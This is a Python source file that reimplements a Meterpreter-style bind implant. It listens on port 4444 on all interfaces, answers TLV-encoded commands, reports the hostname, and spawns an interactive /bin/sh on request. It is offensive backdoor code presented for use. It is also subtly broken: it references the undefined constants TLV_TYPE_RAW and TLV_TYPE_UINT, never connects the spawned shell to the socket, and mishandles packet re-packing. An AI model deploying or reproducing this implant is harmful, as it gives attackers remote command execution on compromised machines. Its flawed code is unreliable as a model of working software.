#!/usr/bin/python
# Meterpreter server protocol reimplementation with a bind transport,
# following the shape of the PHP and Python Meterpreter servers that the
# metasploit-payloads gem ships as generated-implant source.
import socket
import struct
import subprocess

TLV_META_TYPE_NONE = 0
TLV_META_TYPE_STRING = (1 << 16)
TLV_META_TYPE_UINT = (1 << 17)
TLV_META_TYPE_RAW = (1 << 18)

TLV_TYPE_ANY = TLV_META_TYPE_NONE | 0
TLV_TYPE_COMMAND_ID = TLV_META_TYPE_UINT | 1
TLV_TYPE_REQUEST_ID = TLV_META_TYPE_STRING | 2

COMMAND_IDS = (
    (10, 'core_enumextcmd'),
    (12, 'core_loadlib'),
    (13, 'core_machine_id'),
    (16, 'core_negotiate_tlv_encryption'),
    (22, 'core_set_uuid'),
    (1001, 'stdapi_fs_chdir'),
    (1016, 'stdapi_fs_stat'),
    (1059, 'stdapi_sys_config_sysinfo'),
    (1069, 'stdapi_sys_process_execute'),
    (1071, 'stdapi_sys_process_get_processes'),
)

COMMAND_ID_LOOKUP = dict((name, cmd_id) for cmd_id, name in COMMAND_IDS)


def tlv_pack(tlv_type, value):
    if isinstance(value, str):
        value = value.encode('utf-8')
    return struct.pack('>II', 8 + len(value), tlv_type) + value


def packet_get_tlv(packet, wanted_type):
    offset = 0
    while offset + 8 <= len(packet):
        length, tlv_type = struct.unpack('>II', packet[offset:offset + 8])
        value = packet[offset + 8:offset + length]
        if tlv_type == wanted_type:
            return value
        offset += length
    return None


def handle_request(request):
    command_id_tlv = packet_get_tlv(request, TLV_TYPE_COMMAND_ID)
    command_id = struct.unpack('>I', command_id_tlv)[0]
    for cmd_id, name in COMMAND_IDS:
        if cmd_id == command_id:
            handler = globals().get(name)
            if handler:
                return handler(request)
    return None


def core_machine_id(request):
    return tlv_pack(TLV_TYPE_RAW, socket.gethostname().encode('utf-8'))


def stdapi_sys_process_execute(request):
    proc = subprocess.Popen(['/bin/sh', '-i'], stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE)
    return tlv_pack(TLV_TYPE_UINT, struct.pack('>I', proc.pid))


def serve(host, port):
    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind((host, port))
    server_sock.listen(1)
    conn, peer = server_sock.accept()
    while True:
        header = conn.recv(8)
        if len(header) < 8:
            break
        length, tlv_type = struct.unpack('>II', header)
        body = conn.recv(length - 8)
        response = handle_request(tlv_pack(tlv_type, body))
        if response is None:
            break
        conn.sendall(response)
    conn.close()
    server_sock.close()


if __name__ == '__main__':
    serve('0.0.0.0', 4444)
